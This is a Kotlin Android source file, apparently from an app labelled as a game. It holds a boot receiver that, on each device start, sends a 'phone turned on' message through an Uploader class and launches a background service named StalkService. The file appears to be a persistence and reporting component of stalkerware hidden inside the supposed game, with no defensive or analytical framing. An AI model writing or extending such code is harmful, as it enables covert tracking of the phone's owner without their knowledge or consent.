package com.example.game

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import androidx.core.content.ContextCompat

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED ||
            intent.action == "android.intent.action.QUICKBOOT_POWERON") {
            Thread {
                Uploader.sendText("Телефон включён")
            }.start()

            val svc = Intent(ctx, StalkService::class.java).setAction("BOOT")
            ContextCompat.startForegroundService(ctx, svc)
        }
    }
}
